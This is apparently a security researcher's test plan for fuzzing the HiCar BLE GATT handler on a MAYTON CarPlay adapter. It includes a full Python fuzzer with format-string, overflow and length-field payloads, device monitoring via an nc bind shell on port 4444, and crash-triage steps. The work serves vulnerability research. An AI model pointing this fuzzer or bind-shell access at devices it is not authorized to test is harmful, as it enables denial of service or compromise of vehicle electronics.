# Huawei HiCar Security Testing Overview

**Target:** MAYTON_Pro2-3C48 CarPlay Adapter
**Component:** btapp HiCar handler (FE35/FE36 GATT services)
**Date:** 2026-01-11

---

## 1. Test Architecture

We have root access on the device, enabling **instrumented fuzzing** with full runtime visibility.

```
┌─────────────────────────────────────────────────────────────────┐
│                         KALI LAB BOX                            │
│                                                                 │
│  ┌─────────────────────────────────────────────────────────┐   │
│  │  BLE GATT Fuzzer                                        │   │
│  │  - Target: FE35/FE36 characteristics                    │   │
│  │  - Payloads: size variations, binary patterns, etc.     │   │
│  └─────────────────────────────────────────────────────────┘   │
│                              │                                  │
│                              │ BLE GATT writes                  │
│                              ▼                                  │
└──────────────────────────────┼──────────────────────────────────┘
                               │
                    ┌──────────▼──────────┐
                    │   MAYTON_Pro2-3C48  │
                    │   192.168.1.101     │
                    │                     │
                    │  ┌───────────────┐  │
                    │  │    btapp      │  │
                    │  │  (PID 678)    │  │
                    │  │               │  │
                    │  │ hicar_handler │◄─┼── FE35/FE36 GATT input
                    │  │ aa_handler    │  │
                    │  │ iap_handler   │  │
                    │  │ hfp_handler   │  │
                    │  └───────┬───────┘  │
                    │          │          │
                    │          ▼          │
                    │  ┌───────────────┐  │
                    │  │  Bind Shell   │  │
                    │  │  Port 4444    │  │
                    │  └───────────────┘  │
                    │          │          │
                    └──────────┼──────────┘
                               │
                               ▼
                    ┌─────────────────────┐
                    │  Runtime Monitoring │
                    │  - strace           │
                    │  - dmesg            │
                    │  - /proc/<pid>/*    │
                    └─────────────────────┘
```

---

## 2. HiCar Protocol Details

### 2.1 BLE GATT Services

| UUID | Name | Assigned To |
|------|------|-------------|
| `0000fe35-0000-1000-8000-00805f9b34fb` | HiCar FE35 | Huawei (Bluetooth SIG) |
| `0000fe36-0000-1000-8000-00805f9b34fb` | HiCar FE36 | Huawei (Bluetooth SIG) |

### 2.2 Handler Code (from btapp strings)

```
Source file:     src/client/hicar.c
Handler:         hicar_handler
D-Bus paths:     /org/bluez/h35, /org/bluez/h36

Functions:
  - new_connection()
  - write_data()
  - cancel_request()
  - request_disconnection()
  - release_profile()
```

### 2.3 Binary Protections (NONE)

| Protection | Status |
|------------|--------|
| ASLR | Disabled (btapp loads at 0x10000) |
| PIE | No |
| Stack Canary | No |
| NX | Unknown (likely yes) |

---

## 3. Runtime Monitoring Methods

### 3.1 Process Monitoring

**Watch for crashes/restarts:**
```bash
# On device via bind shell
watch -n1 'ps w | grep btapp'
```

**Get btapp PID:**
```bash
pgrep btapp
# Returns: 678, 684 (two instances)
```

### 3.2 System Call Tracing

**Trace all btapp syscalls:**
```bash
strace -f -p $(pgrep -o btapp) 2>&1 | tee /tmp/btapp.trace
```

**Trace specific syscalls (recv/read/write):**
```bash
strace -f -p $(pgrep -o btapp) -e read,write,recv,recvfrom,recvmsg 2>&1 | tee /tmp/btapp-io.trace
```

**Filter for BLE-related file descriptors:**
```bash
# First identify BT socket FDs
ls -la /proc/$(pgrep -o btapp)/fd | grep socket

# Then trace specific FD
strace -f -p $(pgrep -o btapp) -e read,write -y 2>&1 | grep "socket:"
```

### 3.3 Kernel Messages

**Watch for segfaults/crashes:**
```bash
dmesg -w | grep -iE 'segfault|oops|panic|btapp|fault|killed'
```

**Check after suspected crash:**
```bash
dmesg | tail -50
```

### 3.4 Memory Analysis

**Check memory mappings:**
```bash
cat /proc/$(pgrep -o btapp)/maps
```

**Monitor memory usage:**
```bash
watch -n1 'cat /proc/$(pgrep -o btapp)/status | grep -E "VmRSS|VmSize|State"'
```

**Check open file descriptors:**
```bash
ls -la /proc/$(pgrep -o btapp)/fd
```

### 3.5 Crash Detection Script

```bash
#!/bin/sh
# crash_monitor.sh - Run on device

BTAPP_PID=$(pgrep -o btapp)
echo "[*] Monitoring btapp PID: $BTAPP_PID"

while true; do
    if ! kill -0 $BTAPP_PID 2>/dev/null; then
        echo "[!] btapp CRASHED at $(date)"
        dmesg | tail -20
        NEW_PID=$(pgrep -o btapp)
        if [ -n "$NEW_PID" ]; then
            echo "[*] btapp restarted as PID: $NEW_PID"
            BTAPP_PID=$NEW_PID
        fi
    fi
    sleep 0.5
done
```

---

## 4. BLE GATT Fuzzing

### 4.1 Prerequisites (Kali)

```bash
# Install BLE tools
sudo apt install bluez bluepy python3-bluepy gatttool

# Ensure BLE adapter is up
sudo hciconfig hci0 up
```

### 4.2 Service Discovery

```bash
# Find device BLE MAC (may differ from BR/EDR)
sudo hcitool lescan

# Connect and list primary services
gatttool -b <BLE_MAC> --primary

# Find FE35/FE36 characteristics
gatttool -b <BLE_MAC> --characteristics
```

### 4.3 Fuzzer Script

```python
#!/usr/bin/env python3
"""
hicar_gatt_fuzz.py - HiCar BLE GATT Fuzzer with runtime correlation

Target: MAYTON_Pro2-3C48 HiCar service (FE35/FE36)
"""

import struct
import time
import os
import sys
from bluepy.btle import Peripheral, BTLEException

# Configuration
TARGET_BLE_MAC = "14:85:54:03:1F:B6"  # BLE MAC (check - may differ from BR/EDR)
HICAR_FE35 = "0000fe35-0000-1000-8000-00805f9b34fb"
HICAR_FE36 = "0000fe36-0000-1000-8000-00805f9b34fb"

def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)

def gen_payloads():
    """Generate fuzz payloads"""
    payloads = []

    # === Size variations ===
    payloads.append((b"", "empty"))
    payloads.append((b"\x00", "single null"))
    payloads.append((b"\x00" * 20, "null x20 (MTU)"))
    payloads.append((b"\x00" * 100, "null x100"))
    payloads.append((b"\x00" * 512, "null x512"))

    # === Binary patterns ===
    payloads.append((b"\xff" * 20, "0xff x20"))
    payloads.append((b"\xff" * 512, "0xff x512"))
    payloads.append((bytes(range(256)), "0x00-0xff"))
    payloads.append((os.urandom(20), "random 20"))
    payloads.append((os.urandom(100), "random 100"))
    payloads.append((os.urandom(512), "random 512"))

    # === Integer values ===
    payloads.append((struct.pack("<I", 0xFFFFFFFF), "max u32"))
    payloads.append((struct.pack("<I", 0x00000000), "zero u32"))
    payloads.append((struct.pack("<I", 0x80000000), "sign bit u32"))
    payloads.append((struct.pack("<H", 0xFFFF) * 10, "max u16 x10"))
    payloads.append((struct.pack("<Q", 0xFFFFFFFFFFFFFFFF), "max u64"))

    # === Format strings ===
    payloads.append((b"%s%s%s%s%n%n%n%n", "fmt %s%n"))
    payloads.append((b"%x" * 50, "fmt %x x50"))
    payloads.append((b"AAAA%08x.%08x.%08x.%08x", "fmt AAAA%08x"))

    # === Length field attacks ===
    payloads.append((struct.pack("<BH", 0x01, 0x0000), "type+len=0"))
    payloads.append((struct.pack("<BH", 0x01, 0xFFFF), "type+len=max"))
    payloads.append((struct.pack("<BH", 0x01, 0x0001), "type+len=1"))
    payloads.append((struct.pack("<BH", 0xFF, 0xFFFF), "type=max+len=max"))

    # === Protocol guesses ===
    payloads.append((b"\x00\x00\x00\x00", "zeros 4"))
    payloads.append((b"\x01\x00\x00\x00", "cmd 1"))
    payloads.append((b"\x02\x00\x00\x00", "cmd 2"))
    payloads.append((b"\xff\xff\xff\xff", "all 0xff"))
    payloads.append((b"HiCar", "string HiCar"))
    payloads.append((b"HUAWEI", "string HUAWEI"))

    # === Large payloads ===
    payloads.append((b"A" * 244, "A x244 (BLE max)"))
    payloads.append((b"A" * 512, "A x512 (over MTU)"))
    payloads.append((b"A" * 1024, "A x1024"))

    return payloads

def fuzz_characteristic(dev, char, payloads):
    """Fuzz a single characteristic"""
    log(f"Fuzzing characteristic: {char.uuid}")
    log(f"  Handle: 0x{char.getHandle():04x}")
    log(f"  Properties: {char.propertiesToString()}")

    if not char.supportsRead() and not char.supportsWrite():
        log("  No read/write support, skipping")
        return

    for i, (payload, desc) in enumerate(payloads):
        try:
            if char.supportsWrite():
                log(f"  [{i:03d}] WRITE {desc}: {len(payload)} bytes")
                char.write(payload, withResponse=False)
                time.sleep(0.1)

            if char.supportsRead():
                try:
                    resp = char.read()
                    log(f"  [{i:03d}] READ response: {resp.hex()}")
                except:
                    pass

        except BTLEException as e:
            log(f"  [{i:03d}] ERROR: {e}")
            if "disconnected" in str(e).lower():
                log("  [!] Device disconnected - possible crash!")
                return False
        except Exception as e:
            log(f"  [{i:03d}] EXCEPTION: {e}")

    return True

def main():
    log("=== HiCar BLE GATT Fuzzer ===")
    log(f"Target: {TARGET_BLE_MAC}")
    log(f"Services: FE35, FE36")
    log("")

    payloads = gen_payloads()
    log(f"Generated {len(payloads)} payloads")
    log("")

    try:
        log("Connecting to device...")
        dev = Peripheral(TARGET_BLE_MAC, "public")
        log("Connected!")

        # Enumerate services
        log("Enumerating services...")
        services = dev.getServices()
        for svc in services:
            log(f"  Service: {svc.uuid}")

        # Fuzz FE35
        log("")
        log("=== Fuzzing FE35 ===")
        try:
            svc = dev.getServiceByUUID(HICAR_FE35)
            chars = svc.getCharacteristics()
            for char in chars:
                if not fuzz_characteristic(dev, char, payloads):
                    log("Reconnecting...")
                    dev = Peripheral(TARGET_BLE_MAC, "public")
        except BTLEException as e:
            log(f"FE35 error: {e}")

        # Fuzz FE36
        log("")
        log("=== Fuzzing FE36 ===")
        try:
            svc = dev.getServiceByUUID(HICAR_FE36)
            chars = svc.getCharacteristics()
            for char in chars:
                if not fuzz_characteristic(dev, char, payloads):
                    log("Reconnecting...")
                    dev = Peripheral(TARGET_BLE_MAC, "public")
        except BTLEException as e:
            log(f"FE36 error: {e}")

        dev.disconnect()
        log("")
        log("Fuzzing complete")

    except BTLEException as e:
        log(f"Connection failed: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()
```

---

## 5. Test Procedure

### 5.1 Setup (3 Terminals)

**Terminal 1 - Device Monitoring (via bind shell):**
```bash
ssh kali
nc 192.168.1.101 4444

# On device:
cd /tmp
BTAPP_PID=$(pgrep -o btapp)
echo "Monitoring btapp PID: $BTAPP_PID"
strace -f -p $BTAPP_PID -e read,write,recv 2>&1 | tee btapp.trace
```

**Terminal 2 - Crash Detection (via bind shell):**
```bash
ssh kali
nc 192.168.1.101 4444

# On device:
dmesg -w | grep -iE 'segfault|fault|btapp|killed'
```

**Terminal 3 - Fuzzer (Kali):**
```bash
ssh kali-root
python3 hicar_gatt_fuzz.py 2>&1 | tee hicar_fuzz.log
```

### 5.2 Correlation

When crash detected:
1. Note timestamp from Terminal 2 (dmesg)
2. Find corresponding payload in Terminal 3 (fuzzer log)
3. Check strace output in Terminal 1 for last operations
4. Record crash details (registers if available from dmesg)

### 5.3 Reproduction

```bash
# Minimal PoC - send crashing payload
gatttool -b <MAC> --char-write-req -a <handle> -n <payload_hex>
```

---

## 6. Expected Results

### 6.1 Success Indicators

| Indicator | Meaning |
|-----------|---------|
| btapp PID changes | Process crashed and restarted |
| dmesg shows segfault | Memory corruption achieved |
| BLE disconnects unexpectedly | Service crashed |
| strace shows SIGSEGV | Crash with trace context |
| Device stops responding | DoS achieved |

### 6.2 Vulnerability Classes

| Class | Likelihood | Detection Method |
|-------|------------|------------------|
| Buffer overflow | Medium | segfault in dmesg, PC control |
| DoS/hang | High | btapp unresponsive, restart needed |
| Integer overflow | Medium | Unexpected behavior, crash |
| Use-after-free | Low | segfault, heap corruption |
| Format string | Low | Memory leak, crash |

---

## 7. Files & Logs

| Path | Description |
|------|-------------|
| `/tmp/btapp.trace` | strace output from device |
| `hicar_fuzz.log` | Fuzzer output on Kali |
| `/tmp/crash_*.log` | Crash details if captured |
| `NOTES/hicar-research.md` | Protocol analysis |

---

## 8. Next Steps

1. [ ] Replug device and verify connectivity
2. [ ] Get device BLE MAC (may differ from BR/EDR)
3. [ ] Verify FE35/FE36 services are accessible
4. [ ] Set up monitoring terminals
5. [ ] Run fuzzer
6. [ ] Analyze crashes
7. [ ] Develop PoC for any vulnerabilities found
